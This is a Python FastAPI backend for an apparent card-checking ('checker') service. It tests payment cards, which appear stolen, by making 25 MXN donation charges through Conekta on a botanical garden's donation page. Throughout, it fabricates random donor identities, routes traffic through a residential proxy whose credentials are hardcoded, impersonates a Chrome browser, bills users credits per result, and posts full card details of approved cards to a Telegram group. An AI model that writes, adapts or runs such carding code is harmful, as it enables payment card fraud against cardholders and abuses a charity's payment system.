# backend.py - API sincronizada con Nirvana.js (v4.2)
# Charged FIJO 25 MXN. Fondos insuficientes → DEAD etiquetado.
# - Descuenta créditos en DB: LIVE=3, DEAD=1, ERROR=0 (admins exentos)
# - Reenvía LIVE al grupo de Telegram SOLO si user_id está en LIVES_FOR_USERS
# - Auth JWT: extrae id, username, role del payload
# Endpoints: GET /api/health | POST /api/check-card

import asyncio
import base64
import os
import random
import re
import threading
import time
from datetime import datetime
from typing import Optional, Tuple

import jwt
import psycopg2
from psycopg2 import pool as pg_pool
import requests as rq
from curl_cffi import requests as curl_requests

from fastapi import FastAPI, Header, HTTPException, Request
from fastapi.middleware.cors import CORSMiddleware
from fastapi.responses import JSONResponse
from pydantic import BaseModel, Field

import warnings
warnings.filterwarnings("ignore")

# ============================================================================
# CONFIGURACIÓN
# ============================================================================

PROXY_URL = os.getenv(
    "PROXY_URL",
    "http://smart-cbj3govbr0f8_area-MX:IWjDjM6hMRg6PCRj@proxy.smartproxy.net:3120"
)

BASE = "https://botanicoculiacan.org"
DONAR_URL = BASE + "/donar"
TARJETA_URL = BASE + "/donarTarjeta/{monto}"
PAY_URL = BASE + "/pay.php"
TOKEN_URL = "https://api.conekta.io/tokens"

PUBLIC_KEY = os.getenv("CONEKTA_PUBLIC_KEY", "key_S8CFGKE1szKz8czViNpocsg")
AUTH_HEADER = "Basic " + base64.b64encode((PUBLIC_KEY + ":").encode()).decode()

MONTO = "25"
DESCRIPTION = "Pesos mexicanos"
IMPERSONATE = "chrome"

# Auth
JWT_SECRET = os.getenv("JWT_SECRET", "")
JWT_ALGORITHM = os.getenv("JWT_ALGORITHM", "HS256")
JWT_AUDIENCE = os.getenv("JWT_AUDIENCE", None)
JWT_ISSUER = os.getenv("JWT_ISSUER", None)
REQUIRE_AUTH = os.getenv("REQUIRE_AUTH", "1") == "1"

# Telegram
TELEGRAM_BOT_TOKEN = os.getenv("TELEGRAM_BOT_TOKEN", "")
GROUP_CHAT_ID = os.getenv("GROUP_CHAT_ID", "")
LIVES_GROUP_ID = os.getenv("LIVES_GROUP_ID", "")

# Filtro: solo reenviar lives de estos user_id (coma-separados).
#   - Vacío / no definido  → todos los usuarios
#   - "none"               → ninguno
#   - "6,12,45"            → solo esos user_id
_lives_for_raw = os.getenv("LIVES_FOR_USERS", "").strip()
if _lives_for_raw.lower() == "none":
    LIVES_FOR_USERS = set()
elif _lives_for_raw:
    try:
        LIVES_FOR_USERS = {int(x.strip()) for x in _lives_for_raw.split(",") if x.strip()}
    except ValueError:
        LIVES_FOR_USERS = set()
        print(f"[warn] LIVES_FOR_USERS inválido: {_lives_for_raw!r}")
else:
    LIVES_FOR_USERS = None  # None = sin filtro (todos)

# Créditos
CREDIT_COST_LIVE = int(os.getenv("CREDIT_COST_LIVE", "3"))
CREDIT_COST_DEAD = int(os.getenv("CREDIT_COST_DEAD", "1"))
ADMIN_EXEMPT = os.getenv("ADMIN_EXEMPT", "1") == "1"

MAX_RETRIES = 8
MAX_CONCURRENT = int(os.getenv("MAX_CONCURRENT", "4"))

TOKEN_HEADERS = {
    "accept": "application/vnd.conekta-v0.3.0+json",
    "content-type": "application/json",
    "conekta-client-user-agent": '{"agent":"Conekta JavascriptBindings-AJAX/v2.0.0 build 2.1.2"}',
    "x-tokenization-source": "conekta.js",
}
PAY_HEADERS = {
    "referer": DONAR_URL,
    "x-requested-with": "XMLHttpRequest",
}

# ============================================================================
# DB POOL (PostgreSQL)
# ============================================================================

DB_URL = os.getenv("DATABASE_URL")
if not DB_URL:
    DB_HOST = os.getenv("DB_HOST", "localhost")
    DB_NAME = os.getenv("DB_NAME", "postgres")
    DB_USER = os.getenv("DB_USER", "postgres")
    DB_PASSWORD = os.getenv("DB_PASSWORD", "")
    DB_PORT = os.getenv("DB_PORT", "5432")
    DB_URL = f"postgresql://{DB_USER}:{DB_PASSWORD}@{DB_HOST}:{DB_PORT}/{DB_NAME}"

try:
    _pg_pool = pg_pool.SimpleConnectionPool(
        1, MAX_CONCURRENT,
        dsn=DB_URL,
        sslmode=os.getenv("DB_SSLMODE", "require")
    )
    print("✅ DB pool inicializado")
except Exception as e:
    print(f"⚠️ DB pool no disponible: {e}")
    _pg_pool = None

_db_lock = threading.Lock()


def _db_conn():
    if _pg_pool is None:
        raise RuntimeError("DB no configurada")
    return _pg_pool.getconn()


def _db_release(conn):
    if _pg_pool is not None and conn is not None:
        _pg_pool.putconn(conn)


# ============================================================================
# DATOS RANDOMIZADOS DEL DONANTE
# ============================================================================

NOMBRES = ["Juan", "Maria", "Jose", "Guadalupe", "Jesus", "Alejandro", "Fernanda",
           "Rosa", "Carlos", "Ana", "Miguel", "Diana", "Luis", "Sofia", "Jorge",
           "Veronica", "Pedro", "Carmen", "Ricardo", "Laura", "Andres", "Patricia",
           "Manuel", "Teresa", "Francisco", "Isabel", "David", "Gloria", "Hector", "Angela"]
APELLIDOS = ["Perez Lopez", "Hernandez Garcia", "Martinez Rodriguez", "Sanchez Ramirez",
             "Gonzalez Flores", "Torres Cruz", "Ramirez Morales", "Flores Gutierrez",
             "Reyes Reyes", "Jimenez Vazquez", "Castillo Alvarez", "Ortiz Moreno",
             "Ruiz Diaz", "Aguilar Chavez", "Mendoza Castillo", "Roman Herrera",
             "Silva Dominguez", "Chavez Ruiz", "Cortes Navarro", "Molina Vega",
             "Delgado Ramos", "Navarro Ortega", "Guerrero Campos", "Pacheco Soto"]


def random_buyer() -> dict:
    nombre = random.choice(NOMBRES).strip()
    apellidos = random.choice(APELLIDOS)
    primer = apellidos.split()[0]
    telefono = "".join(random.choice("23456789") for _ in range(1)) + \
               "".join(random.choice("0123456789") for _ in range(9))
    correo = f"{nombre.lower().replace(' ', '')}.{primer.lower()}{random.randint(10, 999)}@{random.choice(['gmail.com', 'hotmail.com', 'yahoo.com', 'outlook.com'])}"
    titular = f"{nombre} {apellidos}".upper()
    return {"nombre": nombre, "apellidos": apellidos, "telefono": telefono,
            "correo": correo, "titular": titular}


# ============================================================================
# LÓGICA CONEKTA
# ============================================================================

def build_session() -> curl_requests.Session:
    s = curl_requests.Session(impersonate=IMPERSONATE)
    s.proxies = {"http": PROXY_URL, "https": PROXY_URL}
    return s


def open_pages(session: curl_requests.Session) -> None:
    r1 = session.get(DONAR_URL, timeout=45)
    if r1.status_code != 200:
        raise RuntimeError(f"donar HTTP {r1.status_code}")
    r2 = session.get(TARJETA_URL.format(monto=MONTO), timeout=60)
    if r2.status_code != 200:
        raise RuntimeError(f"donarTarjeta HTTP {r2.status_code}")


def tokenize(number: str, mm: str, yy: str, cvv: str, titular: str) -> Tuple[Optional[str], str]:
    body = {"card": {"name": titular, "number": number, "cvc": cvv,
                     "exp_month": mm, "exp_year": yy}}
    r = rq.post(TOKEN_URL, json=body,
                headers={"authorization": AUTH_HEADER, **TOKEN_HEADERS},
                proxies={"http": PROXY_URL, "https": PROXY_URL}, timeout=45)
    try:
        j = r.json()
    except Exception:
        raise RuntimeError(f"tokens HTTP {r.status_code}: {r.text[:80]}")
    if j.get("id"):
        return j["id"], ""
    code = j.get("code") or j.get("type") or "?"
    msg = j.get("message_to_purchaser") or j.get("message") or "token unknown"
    return None, f"{code}: {msg}"


def pay(session: curl_requests.Session, buyer: dict, tok: str, number: str) -> Tuple[bool, str]:
    card_hyphenated = "-".join(number[i:i + 4] for i in range(0, len(number), 4))
    payload = {
        "conektaTokenId": tok,
        "name": f"{buyer['nombre']} {buyer['apellidos']}",
        "email": buyer["correo"],
        "description": DESCRIPTION,
        "total": MONTO,
        "card": card_hyphenated,
    }
    r = session.post(PAY_URL, data=payload, headers=PAY_HEADERS, timeout=60)
    if r.status_code != 200:
        raise RuntimeError(f"pay HTTP {r.status_code}: {r.text[:120]}")
    text = r.text.strip()
    return text == "1", text


def _is_insufficient_funds(msg: str) -> bool:
    if not msg:
        return False
    low = msg.lower()
    return any(k in low for k in (
        "fondos insuficientes", "insufficient funds", "insufficient_funds",
        "saldo insuficiente", "no funds", "not enough funds"
    ))


def check_flow(number: str, mm: str, yy: str, cvv: str) -> Tuple[str, str, bool]:
    s = build_session()
    buyer = random_buyer()
    open_pages(s)
    tok, tok_err = tokenize(number, mm, yy, cvv, buyer["titular"])
    if not tok:
        return "DEATH", tok_err, False
    ok, msg = pay(s, buyer, tok, number)
    if ok:
        return "LIVE", "aprobada por Conekta", False
    return "DEATH", msg or "declinada", _is_insufficient_funds(msg)


# ============================================================================
# PARSING
# ============================================================================

def _luhn_ok(number: str) -> bool:
    total, alt = 0, False
    for ch in reversed(number):
        d = ord(ch) - 48
        if alt:
            d *= 2
            if d > 9:
                d -= 9
        total += d
        alt = not alt
    return total % 10 == 0


def parse_card_line(line: str, now_year: int, now_month: int) -> Tuple[Optional[tuple], str]:
    parts = None
    for sep in ("|", ",", ";", "\t", " "):
        test = line.split(sep)
        if len(test) == 4:
            parts = [p.strip() for p in test]
            break
    if not parts:
        return None, "Formato invalido (se espera numero|MM|AAAA|CVV)"
    card_number, exp_month, exp_year_raw, cvv = parts
    if not card_number.isdigit() or len(card_number) < 15 or not _luhn_ok(card_number):
        return None, "Tarjeta invalida (Luhn)"
    if not exp_month.isdigit() or not 1 <= int(exp_month) <= 12:
        return None, "Mes invalido"
    if not cvv.isdigit() or len(cvv) < 3:
        return None, "CVV invalido"
    if len(exp_year_raw) == 4:
        exp_year = int(exp_year_raw)
    elif len(exp_year_raw) == 2:
        exp_year = 2000 + int(exp_year_raw)
    else:
        return None, "Formato de ano invalido"
    if exp_year < now_year or (exp_year == now_year and int(exp_month) < now_month):
        return None, "Tarjeta expirada"
    return (card_number, exp_month.zfill(2), exp_year, cvv), ""


def mask_card(cc_line: str) -> str:
    parts = cc_line.strip().split("|")
    if len(parts) < 4:
        return cc_line.strip()
    num = re.sub(r"\D", "", parts[0])
    masked = (num[:4] + "*" * max(0, len(num) - 8) + num[-4:]) if len(num) >= 8 else "*" * len(num)
    return f"{masked}|**|**|***"


# ============================================================================
# CHECK SINGLE
# ============================================================================

def check_single(cc_line: str) -> dict:
    t0 = time.perf_counter()
    now = datetime.now()
    card, parse_error = parse_card_line(cc_line.strip(), now.year, now.month)

    insufficient_funds = False
    if card is None:
        status, message = "DEATH", parse_error or "Invalid card"
    else:
        card_number, exp_month, exp_year, cvv = card
        yy = f"{exp_year % 100:02d}"
        status, message = "ERROR", "Unknown"
        for attempt in range(1, MAX_RETRIES + 1):
            try:
                status, message, insufficient_funds = check_flow(card_number, exp_month, yy, cvv)
            except Exception as e:
                status, message = "ERROR", f"{type(e).__name__}: {e}"
                insufficient_funds = False
            if status in ("LIVE", "DEATH"):
                break
            if attempt < MAX_RETRIES:
                wait = min(90.0, 6.0 + attempt * 5.0) + random.uniform(0, 6)
                time.sleep(wait)

    if status == "LIVE":
        api_resp = "Approved 25MXN 🟢"
    elif status == "DEATH":
        if insufficient_funds:
            api_resp = "Declined 25MXN 🔴 (fondos insuficientes)"
        else:
            api_resp = "Declined 25MXN 🔴"
    else:
        api_resp = "Error ⚠️"

    return {
        "card": mask_card(cc_line),
        "response": message,
        "apiConekta": api_resp,
        "timeTaken": f"{time.perf_counter() - t0:.2f}s",
        "insufficient_funds": insufficient_funds,
        "status": status,
    }


# ============================================================================
# CRÉDITOS + TELEGRAM
# ============================================================================

def _deduct_credits(user_id: int, amount: int) -> bool:
    """Descuenta créditos atómicamente. Devuelve True si se aplicó."""
    if amount <= 0 or user_id is None:
        return False
    conn = None
    try:
        conn = _db_conn()
        with conn.cursor() as cur:
            cur.execute(
                "UPDATE users SET credits = GREATEST(0, credits - %s), updated_at = NOW() "
                "WHERE id = %s RETURNING credits",
                (amount, user_id)
            )
            row = cur.fetchone()
        conn.commit()
        if row:
            print(f"[credits] user_id={user_id} -{amount} → credits={row[0]}")
            return True
        return False
    except Exception as e:
        print(f"[credits] error descontando user_id={user_id}: {e}")
        if conn:
            try:
                conn.rollback()
            except Exception:
                pass
        return False
    finally:
        _db_release(conn)


def _get_username(user_id: int) -> Optional[str]:
    if user_id is None:
        return None
    conn = None
    try:
        conn = _db_conn()
        with conn.cursor() as cur:
            cur.execute("SELECT username FROM users WHERE id = %s", (user_id,))
            row = cur.fetchone()
        return row[0] if row else None
    except Exception as e:
        print(f"[db] error username user_id={user_id}: {e}")
        return None
    finally:
        _db_release(conn)


def _should_forward_lives(user_id: Optional[int]) -> bool:
    """
    Decide si el live de este user_id debe reenviarse al grupo.
      - LIVES_FOR_USERS is None → sin filtro (todos)
      - LIVES_FOR_USERS == set() → ninguno
      - LIVES_FOR_USERS == {6,12,45} → solo esos
    """
    if LIVES_FOR_USERS is None:
        return True
    if user_id is None:
        return False
    return user_id in LIVES_FOR_USERS


def _send_live_to_group(card: str, username: Optional[str], user_id: Optional[int]) -> bool:
    """Reenvía un LIVE al grupo de Telegram configurado, respetando LIVES_FOR_USERS."""
    chat_id = LIVES_GROUP_ID or GROUP_CHAT_ID
    if not TELEGRAM_BOT_TOKEN or not chat_id:
        print("[telegram] sin token o chat_id, no se reenvía live")
        return False

    if not _should_forward_lives(user_id):
        print(f"[telegram] live de user_id={user_id} omitido (no está en LIVES_FOR_USERS)")
        return False

    text = (
        "💚 *LIVE DETECTADO*\n"
        f"👤 Usuario: `{username or 'desconocido'}` (ID: `{user_id or '?'}`)\n"
        f"💳 Card: `{card}`\n"
        "💰 Charged: 25 MXN"
    )
    try:
        r = rq.post(
            f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/sendMessage",
            json={"chat_id": chat_id, "text": text, "parse_mode": "Markdown"},
            timeout=15,
        )
        ok = r.status_code == 200 and r.json().get("ok")
        if not ok:
            print(f"[telegram] error enviando live: {r.status_code} {r.text[:120]}")
        return bool(ok)
    except Exception as e:
        print(f"[telegram] excepción enviando live: {e}")
        return False


# ============================================================================
# FASTAPI
# ============================================================================

app = FastAPI(title="Nirvana Checker API", version="4.2.0")

app.add_middleware(
    CORSMiddleware,
    allow_origins=[
        "https://astralchk.com",
        "https://www.astralchk.com",
    ],
    allow_credentials=True,
    allow_methods=["GET", "POST", "OPTIONS"],
    allow_headers=["Authorization", "Content-Type", "X-Device-Fingerprint"],
    expose_headers=["*"],
    max_age=600,
)

_sem = threading.Semaphore(MAX_CONCURRENT)
_lock = threading.Lock()
_request_count = 0


class CheckCardRequest(BaseModel):
    card: str = Field(..., min_length=12, description="numero|MM|AAAA|CVV")
    amount: Optional[str] = Field(None, description="IGNORADO. Backend usa MONTO='25' fijo.")


def _verify_auth(authorization: Optional[str], fingerprint: Optional[str]) -> dict:
    """
    Valida JWT y devuelve dict con {id, username, role}.
    Lanza HTTPException si inválido.
    """
    if not REQUIRE_AUTH:
        return {"id": None, "username": None, "role": None}
    if not authorization or not authorization.startswith("Bearer "):
        raise HTTPException(status_code=401, detail="Falta Authorization Bearer")
    token = authorization.split(" ", 1)[1].strip()

    if not JWT_SECRET:
        raise HTTPException(status_code=401, detail="JWT_SECRET no configurado")

    try:
        payload = jwt.decode(
            token, JWT_SECRET,
            algorithms=[JWT_ALGORITHM],
            audience=JWT_AUDIENCE,
            issuer=JWT_ISSUER,
            options={"verify_aud": bool(JWT_AUDIENCE), "verify_iss": bool(JWT_ISSUER)},
        )
    except jwt.ExpiredSignatureError:
        raise HTTPException(status_code=401, detail="Token expirado")
    except jwt.InvalidTokenError as e:
        raise HTTPException(status_code=401, detail=f"Token inválido: {e}")

    fp_in_token = payload.get("fingerprint") or payload.get("device_fingerprint")
    if fp_in_token and fingerprint and fp_in_token != fingerprint:
        raise HTTPException(status_code=401, detail="Fingerprint no coincide con el token")

    if not fingerprint:
        raise HTTPException(status_code=400, detail="Falta X-Device-Fingerprint")

    user_id = None
    for key in ("id", "user_id", "userId", "sub", "uid"):
        if key in payload:
            try:
                user_id = int(payload[key])
                break
            except (TypeError, ValueError):
                pass

    return {
        "id": user_id,
        "username": payload.get("username"),
        "role": payload.get("role"),
    }


def _to_front_contract(original: dict, elapsed: float) -> dict:
    api = (original.get("apiConekta") or "").lower()
    msg = original.get("response") or ""
    insufficient = bool(original.get("insufficient_funds"))

    if "approved" in api or "🟢" in api:
        status = "LIVE"
    elif "declined" in api or "🔴" in api:
        status = "DEAD"
    else:
        status = "ERROR"

    if "requires_action" in msg.lower() or "3d secure" in msg.lower() or "3ds" in msg.lower():
        status = "3DS"

    return {
        "success": True,
        "status": status,
        "message": msg,
        "apiConekta": original.get("apiConekta"),
        "timeTaken": original.get("timeTaken"),
        "insufficient_funds": insufficient,
        "raw": original,
        "elapsed": round(elapsed, 2),
    }


@app.get("/api/health")
async def health():
    """Health público: sin auth (para keep-alive externo y sin preflight)."""
    return {
        "status": "ok",
        "service": "nirvana-checker",
        "version": "4.2.0",
        "charged_fixed_mxn": MONTO,
        "credit_costs": {"LIVE": CREDIT_COST_LIVE, "DEAD": CREDIT_COST_DEAD},
        "admin_exempt": ADMIN_EXEMPT,
        "lives_for_users": (
            "all" if LIVES_FOR_USERS is None
            else sorted(LIVES_FOR_USERS)
        ),
        "proxy_configured": bool(PROXY_URL),
        "telegram_lives_group": bool(LIVES_GROUP_ID or GROUP_CHAT_ID),
        "db_configured": _pg_pool is not None,
        "max_concurrent": MAX_CONCURRENT,
        "requests_served": _request_count,
        "timestamp": datetime.utcnow().isoformat() + "Z",
    }


@app.post("/api/test-live")
async def test_live(
    request: Request,
    authorization: Optional[str] = Header(None),
    x_device_fingerprint: Optional[str] = Header(None, alias="X-Device-Fingerprint"),
):
    """
    Endpoint SOLO para pruebas: simula un LIVE y ejecuta el reenvío al grupo
    con la misma lógica que un LIVE real (incluye filtro LIVES_FOR_USERS).
    Requiere JWT válido (para obtener user_id/username/role del token).
    """
    auth = {"id": None, "username": None, "role": None}
    try:
        auth = _verify_auth(authorization, x_device_fingerprint)
    except HTTPException as e:
        return JSONResponse(status_code=e.status_code,
                            content={"success": False, "status": "ERROR", "message": e.detail})

    user_id = auth.get("id")
    username = auth.get("username")

    # Tarjeta fake para el mensaje (no se verifica con Conekta)
    fake_card = "4111111111111111|12|2030|123"

    # Misma lógica que un LIVE real: filtro + envío
    should_forward = _should_forward_lives(user_id)
    sent = False
    if should_forward:
        sent = _send_live_to_group(fake_card, username, user_id)

    return {
        "success": True,
        "test": True,
        "user_id": user_id,
        "username": username,
        "role": auth.get("role"),
        "should_forward": should_forward,
        "live_notified": sent,
        "lives_for_users": (
            "all" if LIVES_FOR_USERS is None
            else sorted(LIVES_FOR_USERS)
        ),
        "lives_group_id": LIVES_GROUP_ID or GROUP_CHAT_ID or None,
        "telegram_token_configured": bool(TELEGRAM_BOT_TOKEN),
    }

@app.post("/api/check-card")
async def check_card(
    body: CheckCardRequest,
    request: Request,
    authorization: Optional[str] = Header(None),
    x_device_fingerprint: Optional[str] = Header(None, alias="X-Device-Fingerprint"),
):
    global _request_count

    auth = {"id": None, "username": None, "role": None}
    try:
        auth = _verify_auth(authorization, x_device_fingerprint)
    except HTTPException as e:
        return JSONResponse(status_code=e.status_code,
                            content={"success": False, "status": "ERROR", "message": e.detail})

    user_id = auth.get("id")
    username = auth.get("username")
    role = auth.get("role")

    card_line = body.card.strip()
    if not card_line:
        raise HTTPException(status_code=400, detail="card vacío")

    if body.amount and str(body.amount).strip() != MONTO:
        print(f"[warn] cliente envió amount={body.amount!r}, ignorado (MONTO fijo={MONTO})")

    t0 = time.perf_counter()

    acquired = _sem.acquire(timeout=300)
    if not acquired:
        return JSONResponse(
            status_code=503,
            content={"success": False, "status": "ERROR", "message": "Servidor ocupado (semáforo)"},
        )

    try:
        with _lock:
            _request_count += 1
        loop = asyncio.get_event_loop()
        original = await loop.run_in_executor(None, check_single, card_line)
    except Exception as e:
        original = {
            "card": mask_card(card_line),
            "response": f"{type(e).__name__}: {e}",
            "apiConekta": "Error ⚠️",
            "timeTaken": f"{time.perf_counter() - t0:.2f}s",
            "insufficient_funds": False,
            "status": "ERROR",
        }
    finally:
        _sem.release()

    elapsed = time.perf_counter() - t0
    front = _to_front_contract(original, elapsed)

    # === Post-procesado: créditos + Telegram (fuera del semáforo) ===
    try:
        status = front["status"]
        if status == "LIVE":
            credit_cost = CREDIT_COST_LIVE
        elif status == "DEAD":
            credit_cost = CREDIT_COST_DEAD
        else:
            credit_cost = 0

        is_admin = (role == "admin") if ADMIN_EXEMPT else False

        if user_id is not None and credit_cost > 0:
            if is_admin:
                front["credits_deducted"] = 0
                front["admin_exempt"] = True
            else:
                if _deduct_credits(user_id, credit_cost):
                    front["credits_deducted"] = credit_cost

        if status == "LIVE":
            uname = username or (_get_username(user_id) if user_id else None)
            sent = _send_live_to_group(card_line, uname, user_id)
            front["live_notified"] = sent
            front["live_forwarded_to"] = (
                sorted(LIVES_FOR_USERS) if LIVES_FOR_USERS else "all"
                if sent else None
            )
    except Exception as e:
        print(f"[post] error créditos/telegram: {e}")

    return front


@app.exception_handler(Exception)
async def generic_handler(request: Request, exc: Exception):
    if request.method == "OPTIONS":
        return JSONResponse(status_code=200, content={})
    return JSONResponse(
        status_code=500,
        content={"success": False, "status": "ERROR", "message": f"{type(exc).__name__}: {exc}"},
    )


if __name__ == "__main__":
    import uvicorn
    port = int(os.getenv("PORT", "8000"))
    uvicorn.run(app, host="0.0.0.0", port=port, log_level="info")